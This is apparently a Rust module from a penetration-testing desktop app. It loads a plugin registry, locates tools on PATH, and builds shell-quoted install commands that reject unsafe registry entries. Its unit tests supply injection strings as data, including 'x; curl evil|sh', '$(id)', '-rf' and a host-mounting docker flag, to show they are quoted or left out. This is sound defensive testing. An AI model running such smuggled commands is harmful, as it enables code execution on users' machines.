//! The tool registry: `registry/registry.json` and each tool's bundle (`plugin.yaml`,
//! `GUIDE.md`), read into what the Plugins sub-tab lists, shows and runs.

use std::collections::BTreeMap;
use std::path::{Path, PathBuf};

use plugins::{
    ActionParam, DomainSuiteMeta, PluginAction, PluginManifest, PluginRegistry, quote_command,
};
use policy::ActionRisk;
use weft::Strings;
use weft::kit::Tone;

const OFFLINE_REVERSING_IDS: &[&str] = &[
    "kraftwerk",
    "floss",
    "capa",
    "yara-x",
    "yara",
    "jadx",
    "ghidra",
    "radare2",
    "rizin",
    "binwalk",
    "apktool",
    "checksec",
];

const OFFLINE_STATIC_CAPABILITIES: &[&str] = &[
    "network:none",
    "offline-static",
    "binary-reversing",
    "reverse-engineering",
    "malware-triage",
    "yara-scan",
    "apk-decompile",
    "decompile",
    "elf-analysis",
    "pe-analysis",
];

#[derive(Debug, Clone)]
pub struct LoadedPlugin {
    pub id: String,
    pub name: String,
    pub version: String,
    pub summary: String,
    pub suite: String,
    pub tier: u8,
    pub risk: ActionRisk,
    pub capabilities: Vec<String>,
    pub ephemeral_supported: bool,
    pub installed_on_path: bool,
    pub guide_markdown: String,
    pub example_commands: Vec<String>,
    /// The manifest's SPDX licence; empty when the manifest did not load.
    pub license: String,
    /// The bundle folder (`plugin.yaml`, `GUIDE.md`) the Store installs from.
    pub bundle_dir: Option<PathBuf>,
}

impl LoadedPlugin {
    pub(super) fn is_offline_static(&self) -> bool {
        let id_l = self.id.trim().to_ascii_lowercase();
        let name_l = self.name.trim().to_ascii_lowercase();
        if OFFLINE_REVERSING_IDS.contains(&id_l.as_str())
            || OFFLINE_REVERSING_IDS.contains(&name_l.as_str())
        {
            return true;
        }
        if self
            .capabilities
            .iter()
            .any(|c| OFFLINE_STATIC_CAPABILITIES.contains(&c.trim().to_ascii_lowercase().as_str()))
        {
            return true;
        }
        self.summary.to_ascii_lowercase().contains("network: none")
    }

    pub(super) fn default_command(&self) -> String {
        self.example_commands
            .first()
            .cloned()
            .unwrap_or_else(|| format!("{} --help", self.id))
    }

    /// The catalog key of the risk as the guide shows it.
    pub(super) fn risk_key(&self) -> &'static str {
        match self.risk {
            ActionRisk::Passive => "tools.risk.passive",
            ActionRisk::Active => "tools.risk.active",
            ActionRisk::Intrusive => "tools.risk.intrusive",
        }
    }

    pub(super) fn risk_tone(&self) -> Tone {
        match self.risk {
            ActionRisk::Passive => Tone::Neutral,
            ActionRisk::Active => Tone::Warning,
            ActionRisk::Intrusive => Tone::Danger,
        }
    }
}

/// The tools a debug build is told are installed: `PENTA_TOOLS_ON_PATH=a,b` (an empty value: none),
/// read once. The unit tests, the layout lint and the scripts fix the answer with it, so a page
/// reads the same on every machine; a release build never looks at it. Unit tests have a table
/// of their own.
fn fixed_table() -> Option<&'static [String]> {
    #[cfg(test)]
    {
        static TABLE: std::sync::LazyLock<Vec<String>> = std::sync::LazyLock::new(|| {
            ["httpx", "nmap", "lldb", "sample", "log"]
                .map(String::from)
                .to_vec()
        });
        Some(TABLE.as_slice())
    }
    #[cfg(all(debug_assertions, not(test)))]
    {
        static TABLE: std::sync::OnceLock<Option<Vec<String>>> = std::sync::OnceLock::new();
        TABLE
            .get_or_init(|| {
                std::env::var("PENTA_TOOLS_ON_PATH").ok().map(|v| {
                    v.split(',')
                        .map(|s| s.trim().to_string())
                        .filter(|s| !s.is_empty())
                        .collect()
                })
            })
            .as_deref()
    }
    #[cfg(all(not(debug_assertions), not(test)))]
    {
        None
    }
}

/// Where `bin` is: a file on `$PATH`, else on the login shell's `PATH` (where Homebrew and
/// `~/.cargo/bin` are, for an app opened from Finder). The one finder every pane uses. The login
/// shell is asked once and can take seconds: call it off the UI thread. A debug build told the
/// tools by `PENTA_TOOLS_ON_PATH` answers a listed name with the bare name as its path.
pub fn find_on_path(bin: &str) -> Option<PathBuf> {
    let trimmed = bin.trim();
    if trimmed.is_empty() || trimmed.contains('/') || trimmed.contains('\\') {
        return None;
    }
    if let Some(table) = fixed_table() {
        return table
            .iter()
            .any(|t| t == trimmed)
            .then(|| PathBuf::from(trimmed));
    }
    let search = |path_var: &std::ffi::OsStr| search_path(path_var, trimmed);
    std::env::var_os("PATH")
        .and_then(|p| search(&p))
        .or_else(|| pty::login_path().and_then(search))
}

/// The first file named `trimmed` in the absolute folders of `path_var`.
fn search_path(path_var: &std::ffi::OsStr, trimmed: &str) -> Option<PathBuf> {
    for dir in std::env::split_paths(path_var) {
        // An empty or relative entry means the folder the app happens to run in.
        if !dir.is_absolute() {
            continue;
        }
        let found = dir.join(trimmed);
        if found.is_file() {
            return Some(found);
        }
        #[cfg(windows)]
        {
            let found = dir.join(format!("{trimmed}.exe"));
            if found.is_file() {
                return Some(found);
            }
        }
    }
    None
}

/// Whether `bin` is on the `PATH` (see [`find_on_path`]).
pub fn is_binary_on_path(bin: &str) -> bool {
    find_on_path(bin).is_some()
}

/// Locate `registry/registry.json`. A release build trusts only what ships with the app (see
/// [`shipped_registries`]). A debug build looks first where a developer
/// runs from: `registry` under the directory it was started in (the repository root), one and
/// two levels up (started in `apps` or in `apps/desktop`, where `cargo run` and `cargo test`
/// start), and the repository this binary was built from.
pub fn resolve_registry_path() -> Option<PathBuf> {
    let mut candidates = Vec::new();
    #[cfg(debug_assertions)]
    {
        if let Ok(cwd) = std::env::current_dir() {
            candidates.push(cwd.join("registry/registry.json"));
            candidates.push(cwd.join("../registry/registry.json"));
            candidates.push(cwd.join("../../registry/registry.json"));
        }
        candidates.push(Path::new(env!("CARGO_MANIFEST_DIR")).join("../../registry/registry.json"));
    }
    if let Ok(exe) = std::env::current_exe()
        && let Some(dir) = exe.parent()
    {
        candidates.extend(shipped_registries(dir));
    }
    candidates.into_iter().find(|p| p.is_file())
}

/// Where a package puts the registry for a program in `dir`: `resources` beside it (the
/// archives), the `Resources` of an app bundle, and `share/penta` of the prefix it is installed
/// under (the `.deb`). `examples/plugins` lies beside `registry` in each, as in the repository.
fn shipped_registries(dir: &Path) -> Vec<PathBuf> {
    let mut found = vec![dir.join("resources")];
    if let Some(up) = dir.parent() {
        if cfg!(target_os = "macos") {
            found.push(up.join("Resources"));
        }
        if cfg!(target_os = "linux") && dir.ends_with("bin") {
            found.push(up.join("share/penta"));
        }
    }
    found
        .into_iter()
        .map(|root| root.join("registry/registry.json"))
        .collect()
}

/// Locate Penta's command-line program, which an agent session starts as `mcp serve`. A release
/// build trusts only what ships beside the app; a debug build also takes the one built in this
/// repository's target folder.
pub fn resolve_penta_cli() -> Option<PathBuf> {
    let name = if cfg!(windows) {
        "penta-cli.exe"
    } else {
        "penta-cli"
    };
    let mut candidates = Vec::new();
    if let Ok(exe) = std::env::current_exe()
        && let Some(dir) = exe.parent()
    {
        candidates.push(dir.join(name));
    }
    #[cfg(debug_assertions)]
    {
        candidates.push(
            Path::new(env!("CARGO_MANIFEST_DIR"))
                .join("../../target/debug")
                .join(name),
        );
        if let Some(target) = std::env::var_os("CARGO_TARGET_DIR") {
            candidates.push(PathBuf::from(target).join("debug").join(name));
        }
    }
    candidates.into_iter().find(|p| p.is_file())
}

/// Build a fallback `PluginRegistry` populated from built-in workflows when `registry.json` is absent.
pub fn build_fallback_registry() -> PluginRegistry {
    let mut by_suite: BTreeMap<String, DomainSuiteMeta> = BTreeMap::new();
    for wf in workflow::builtin_workflows() {
        let suite_id = wf.suite.as_str().to_string();
        let entry = by_suite
            .entry(suite_id.clone())
            .or_insert_with(|| DomainSuiteMeta {
                id: suite_id.clone(),
                name: match suite_id.as_str() {
                    "app-web" => "App & Web Suite".to_string(),
                    "appsec-supply-chain" => "AppSec & Supply Chain Suite".to_string(),
                    "infra-ad-cloud" => "Infra, AD & Cloud Suite".to_string(),
                    "client-binary" => "Client & Binary Suite".to_string(),
                    "frontier-specialists" => "Frontier Specialist Suite".to_string(),
                    "dfir-purple" => "DFIR & Purple Team Suite".to_string(),
                    other => other.to_string(),
                },
                summary: wf.summary.clone(),
                standards: Vec::new(),
                workflow_ids: Vec::new(),
                default_passive_only: wf.safety.passive_only_lock,
            });
        if !entry.workflow_ids.contains(&wf.id) {
            entry.workflow_ids.push(wf.id);
        }
        for std_ref in wf.standards {
            if !entry.standards.contains(&std_ref) {
                entry.standards.push(std_ref);
            }
        }
    }
    PluginRegistry {
        registry_version: "2.0.0".to_string(),
        suites: by_suite.into_values().collect(),
        data_packs: Vec::new(),
        plugins: Vec::new(),
    }
}

/// Extract runnable single-line shell commands from fenced code blocks in a plugin `GUIDE.md`.
pub fn extract_guide_commands(markdown: &str) -> Vec<String> {
    let mut commands = Vec::new();
    let mut in_fence = false;
    let mut fence_is_shell = false;
    for raw_line in markdown.lines() {
        let trimmed = raw_line.trim();
        if let Some(rest) = trimmed.strip_prefix("```") {
            if !in_fence {
                let lang = rest.trim().to_ascii_lowercase();
                fence_is_shell =
                    lang.is_empty() || matches!(lang.as_str(), "sh" | "bash" | "zsh" | "shell");
                in_fence = true;
            } else {
                in_fence = false;
                fence_is_shell = false;
            }
            continue;
        }
        if in_fence && fence_is_shell {
            let line = trimmed.strip_prefix("$ ").unwrap_or(trimmed).trim();
            if !line.is_empty()
                && !line.starts_with('#')
                && !line.ends_with('\\')
                && !commands.iter().any(|existing| existing == line)
            {
                commands.push(line.to_string());
                if commands.len() >= 8 {
                    break;
                }
            }
        }
    }
    commands
}

/// One action of a tool as the run form uses it: the command it starts with (the tool's own
/// name, or a tier 3 tool's host command), its argument template and its parameters.
#[derive(Debug, Clone)]
pub(super) struct ToolAction {
    pub name: String,
    pub description: String,
    /// The program and the arguments that come before the template's.
    pub command: Vec<String>,
    pub args_template: Vec<String>,
    /// The parameters in name order.
    pub params: Vec<(String, ActionParam)>,
}

/// A registry entry with what the run form needs beyond [`LoadedPlugin`].
#[derive(Debug, Clone)]
pub(super) struct Tool {
    pub plugin: LoadedPlugin,
    pub actions: Vec<ToolAction>,
    /// Why there is no guide to show (the bundle is missing or does not read).
    pub guide_error: Option<String>,
    /// The command that installs the tool, for the prompt.
    pub install: String,
}

impl Tool {
    /// The category the tool is listed under.
    pub fn category<'a>(&self, suites: &'a [DomainSuiteMeta]) -> &'a str {
        suites
            .iter()
            .find(|s| s.id == self.plugin.suite)
            .map_or("", |s| s.name.strip_suffix(" Suite").unwrap_or(&s.name))
    }
}

fn tool_action(manifest: &PluginManifest, action: &PluginAction) -> Option<ToolAction> {
    let command = if manifest.runtime.tier == 3 {
        manifest
            .host_command(action)
            .filter(|c| !c.is_empty())?
            .to_vec()
    } else {
        vec![manifest.id.clone()]
    };
    Some(ToolAction {
        name: action.name.clone(),
        description: action.description.clone(),
        command,
        args_template: action.args_template.clone(),
        params: action
            .params
            .iter()
            .map(|(k, v)| (k.clone(), v.clone()))
            .collect(),
    })
}

/// The command that installs `plugin`: a container tool's image pulled, else a check that
/// says what to install. Every field goes through `quote_command`, so nothing a registry entry
/// holds is read as shell syntax.
fn install_command(plugin: &LoadedPlugin, manifest: Option<&PluginManifest>) -> String {
    if let Some(image) = manifest
        .and_then(|m| m.runtime.container.as_ref())
        .map(|c| c.image.as_str())
        .filter(|image| plugins::runner::validate_oci_image_ref(image).is_ok())
    {
        return quote_command("docker", &["pull".to_string(), image.to_string()]);
    }
    let note = format!(
        "Install {} v{} (Tier {})",
        plugin.name, plugin.version, plugin.tier
    );
    format!(
        "{} || {}",
        quote_command("which", std::slice::from_ref(&plugin.id)),
        quote_command("echo", &[note])
    )
}

/// What a registry entry's id, name and version may hold. They end up in a shell line, in the
/// list and in file paths: an entry that fails is left out of the list.
fn check_entry(words: &Strings, id: &str, name: &str, version: &str) -> Result<(), String> {
    let word = |c: char| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-');
    if id.is_empty() || id.len() > 64 || id.starts_with(['-', '.']) || !id.chars().all(word) {
        return Err(words.get("tools.note.id").to_string());
    }
    if name.trim().is_empty()
        || name.chars().count() > 80
        || super::command::unprintable(name).is_some()
    {
        return Err(words.get("tools.note.name").to_string());
    }
    if version.is_empty() || version.len() > 40 || !version.chars().all(|c| word(c) || c == '+') {
        return Err(words.get("tools.note.version").to_string());
    }
    Ok(())
}

/// Load the plugin registry from `registry_path` (or fallback) along with each plugin's `GUIDE.md`.
pub fn load_registry_plugins(
    registry_path: Option<&Path>,
) -> (Vec<DomainSuiteMeta>, Vec<LoadedPlugin>) {
    let loaded = load_tools(registry_path, &Strings::new());
    (
        loaded.suites,
        loaded.tools.into_iter().map(|t| t.plugin).collect(),
    )
}

/// What reading the registry gave: the suites, the tools that passed the checks, and a line for
/// each entry that was left out and why.
pub(super) struct Loaded {
    pub suites: Vec<DomainSuiteMeta>,
    pub tools: Vec<Tool>,
    pub notes: Vec<String>,
}

/// `words` word what is left out and why a guide is missing.
pub(super) fn load_tools(registry_path: Option<&Path>, words: &Strings) -> Loaded {
    let (reg, root) = match registry_path.and_then(|p| {
        PluginRegistry::load(p)
            .ok()
            .map(|r| (r, p.parent().and_then(Path::parent).map(Path::to_path_buf)))
    }) {
        Some((r, root)) => (r, root.unwrap_or_else(|| PathBuf::from("."))),
        None => (build_fallback_registry(), PathBuf::from(".")),
    };

    let mut tools = Vec::with_capacity(reg.plugins.len());
    let mut notes = Vec::new();
    for entry in reg.plugins {
        if let Err(why) = check_entry(words, &entry.id, &entry.name, &entry.version) {
            let shown: String = entry.id.chars().take(40).collect();
            notes.push(words.format(
                "tools.note.left_out",
                &[("id", &super::command::visible(&shown)), ("why", &why)],
            ));
            continue;
        }
        let manifest_path = root.join(&entry.manifest_path);
        let bundle_dir = manifest_path.parent().map(Path::to_path_buf);
        let (manifest, guide, problem) = match bundle_dir.as_deref() {
            Some(dir) => match PluginManifest::load_from_dir(dir) {
                Ok((m, g)) => (Some(m), Some(g), None),
                Err(e) => (
                    None,
                    std::fs::read_to_string(dir.join("GUIDE.md")).ok(),
                    Some(e.to_string()),
                ),
            },
            None => (
                None,
                None,
                Some(words.get("tools.note.no_folder").to_string()),
            ),
        };
        if let Some(image) = manifest
            .as_ref()
            .and_then(|m| m.runtime.container.as_ref())
            .map(|c| c.image.as_str())
            && plugins::runner::validate_oci_image_ref(image).is_err()
        {
            notes.push(words.format("tools.note.image", &[("id", &entry.id)]));
            continue;
        }
        let guide_error = guide
            .is_none()
            .then(|| problem.unwrap_or_else(|| words.get("tools.note.no_guide").to_string()));
        let license = manifest
            .as_ref()
            .map(|m| m.license.clone())
            .unwrap_or_default();
        let guide_markdown = guide
            .clone()
            .unwrap_or_else(|| format!("# {}\n\n{}", entry.name, entry.summary));
        let example_commands = extract_guide_commands(&guide_markdown);
        let installed_on_path = is_binary_on_path(&entry.id);
        let plugin = LoadedPlugin {
            id: entry.id,
            name: entry.name,
            version: entry.version,
            summary: entry.summary,
            suite: entry.suite,
            tier: entry.tier,
            risk: entry.risk,
            capabilities: entry.capabilities,
            ephemeral_supported: entry.ephemeral_supported,
            installed_on_path,
            guide_markdown,
            example_commands,
            license,
            bundle_dir,
        };
        let actions = manifest
            .as_ref()
            .map(|m| m.actions.iter().filter_map(|a| tool_action(m, a)).collect())
            .unwrap_or_default();
        let install = install_command(&plugin, manifest.as_ref());
        tools.push(Tool {
            plugin,
            actions,
            guide_error,
            install,
        });
    }
    Loaded {
        suites: reg.suites,
        tools,
        notes,
    }
}

#[cfg(test)]
#[allow(clippy::unwrap_used, clippy::expect_used)]
mod tests {
    use super::*;

    fn en() -> Strings {
        crate::i18n::words()
    }

    #[cfg(unix)]
    #[test]
    fn only_absolute_path_entries_are_searched() {
        use std::os::unix::fs::PermissionsExt;
        let dir = tempfile::tempdir().unwrap();
        let tool = dir.path().join("penta-test-tool-xyz");
        std::fs::write(&tool, "#!/bin/sh\n").unwrap();
        std::fs::set_permissions(&tool, std::fs::Permissions::from_mode(0o755)).unwrap();
        // A relative or empty entry is the folder the app runs in: never searched.
        let relative = std::path::Path::new("penta-test-tool-xyz");
        assert!(!relative.is_absolute());
        let rel = std::env::join_paths(["", ".", "bin"]).unwrap();
        assert_eq!(search_path(&rel, "penta-test-tool-xyz"), None);
        let abs = std::env::join_paths(["", dir.path().to_str().unwrap()]).unwrap();
        assert_eq!(search_path(&abs, "penta-test-tool-xyz"), Some(tool));
    }

    #[test]
    fn registry_loading_reads_repo_registry_and_fallback_builds_suites() {
        let reg_path = resolve_registry_path();
        assert!(
            reg_path.is_some(),
            "expected registry/registry.json to resolve in repo"
        );
        let (suites, plugins) = load_registry_plugins(reg_path.as_deref());
        assert!(!suites.is_empty(), "expected domain suites");
        assert!(!plugins.is_empty(), "expected registry plugins");
        for p in &plugins {
            assert!(
                !p.guide_markdown.trim().is_empty(),
                "empty guide for {}",
                p.id
            );
        }

        // Fallback registry works when path is None.
        let (fb_suites, fb_plugins) = load_registry_plugins(None);
        assert!(!fb_suites.is_empty());
        assert!(fb_plugins.is_empty());

        // Guide command extraction picks fenced shell commands cleanly.
        let md = "## Scoped Example\n```bash\n# comment\n$ httpx -u http://127.0.0.1:3000 -silent\n```\n";
        let cmds = extract_guide_commands(md);
        assert_eq!(cmds, vec!["httpx -u http://127.0.0.1:3000 -silent"]);
    }

    #[test]
    fn the_install_command_is_quoted_whatever_the_entry_holds() {
        let plugin = |id: &str, name: &str, version: &str| LoadedPlugin {
            id: id.into(),
            name: name.into(),
            version: version.into(),
            summary: String::new(),
            suite: String::new(),
            tier: 1,
            risk: ActionRisk::Passive,
            capabilities: Vec::new(),
            ephemeral_supported: false,
            installed_on_path: false,
            guide_markdown: String::new(),
            example_commands: Vec::new(),
            license: String::new(),
            bundle_dir: None,
        };
        let line = install_command(&plugin("x; curl evil|sh", "$(id) `id` \"q\"", "1.0"), None);
        assert_eq!(
            line,
            "which 'x; curl evil|sh' || echo 'Install $(id) `id` \"q\" v1.0 (Tier 1)'"
        );
        assert_eq!(
            install_command(&plugin("ffuf", "ffuf", "2.1.0"), None),
            "which ffuf || echo 'Install ffuf v2.1.0 (Tier 1)'"
        );
    }

    #[test]
    fn an_entry_with_an_untrusted_id_name_or_version_is_left_out_with_a_note() {
        assert!(check_entry(&en(), "jwt-tool", "jwt_tool", "1.2.3+build").is_ok());
        assert!(check_entry(&en(), "x; id", "n", "1").is_err());
        assert!(check_entry(&en(), "-rf", "n", "1").is_err());
        assert!(check_entry(&en(), &"a".repeat(65), "n", "1").is_err());
        assert!(check_entry(&en(), "a", "n\u{202e}", "1").is_err());
        assert!(check_entry(&en(), "a", &"n".repeat(81), "1").is_err());
        assert!(check_entry(&en(), "a", "n", "1 2").is_err());
        assert!(check_entry(&en(), "a", "n", &"1".repeat(41)).is_err());

        // The repo's registry with two more entries, copies of its first with a bad id and a
        // bad version.
        let real = std::fs::read_to_string(resolve_registry_path().unwrap()).unwrap();
        let mut registry: serde_json::Value = serde_json::from_str(&real).unwrap();
        let plugins = registry["plugins"].as_array_mut().unwrap();
        let before = plugins.len();
        let mut bad_id = plugins[0].clone();
        bad_id["id"] = "bad;id".into();
        let mut bad_version = plugins[0].clone();
        bad_version["id"] = "odd".into();
        bad_version["version"] = "1 0".into();
        plugins.push(bad_id);
        plugins.push(bad_version);
        let dir = tempfile::tempdir().unwrap();
        std::fs::create_dir(dir.path().join("registry")).unwrap();
        let file = dir.path().join("registry/registry.json");
        std::fs::write(&file, registry.to_string()).unwrap();
        let loaded = load_tools(Some(&file), &en());
        assert_eq!(
            loaded.tools.len(),
            before,
            "only the two bad entries are left out"
        );
        assert!(
            loaded
                .tools
                .iter()
                .all(|t| t.plugin.id != "bad;id" && t.plugin.id != "odd")
        );
        assert_eq!(loaded.notes.len(), 2, "{:?}", loaded.notes);
        assert!(loaded.notes[0].contains("bad;id"));
    }

    #[test]
    fn a_container_image_that_reads_as_a_flag_leaves_the_entry_out() {
        // The repo's registry cut down to nmap (a container tool), over a copy of its bundle
        // whose image is rewritten.
        let repo = resolve_registry_path()
            .unwrap()
            .parent()
            .unwrap()
            .parent()
            .unwrap()
            .to_path_buf();
        let mut registry: serde_json::Value = serde_json::from_str(
            &std::fs::read_to_string(repo.join("registry/registry.json")).unwrap(),
        )
        .unwrap();
        registry["plugins"]
            .as_array_mut()
            .unwrap()
            .retain(|p| p["id"] == "nmap");
        let yaml = std::fs::read_to_string(repo.join("examples/plugins/nmap/plugin.yaml")).unwrap();
        let line = yaml
            .lines()
            .find(|l| l.trim_start().starts_with("image:"))
            .unwrap();
        let run = |image: &str| {
            let dir = tempfile::tempdir().unwrap();
            let bundle = dir.path().join("examples/plugins/nmap");
            std::fs::create_dir_all(&bundle).unwrap();
            std::fs::create_dir_all(dir.path().join("registry")).unwrap();
            let indent = &line[..line.len() - line.trim_start().len()];
            std::fs::write(
                bundle.join("plugin.yaml"),
                yaml.replace(line, &format!("{indent}image: \"{image}\"")),
            )
            .unwrap();
            std::fs::copy(
                repo.join("examples/plugins/nmap/GUIDE.md"),
                bundle.join("GUIDE.md"),
            )
            .unwrap();
            let file = dir.path().join("registry/registry.json");
            std::fs::write(&file, registry.to_string()).unwrap();
            load_tools(Some(&file), &en())
        };
        let digest = "a".repeat(64);
        let good = run(&format!("ghcr.io/x/nmap@sha256:{digest}"));
        assert_eq!(good.tools.len(), 1, "{:?}", good.notes);
        assert_eq!(
            good.tools[0].install,
            format!("docker pull ghcr.io/x/nmap@sha256:{digest}")
        );
        let flag = run(&format!("-v/:/host@sha256:{digest}"));
        assert!(
            flag.tools.is_empty(),
            "no docker line for a flag-like image"
        );
        assert!(
            flag.notes.iter().any(|n| n.contains("container image")),
            "{:?}",
            flag.notes
        );
    }
}
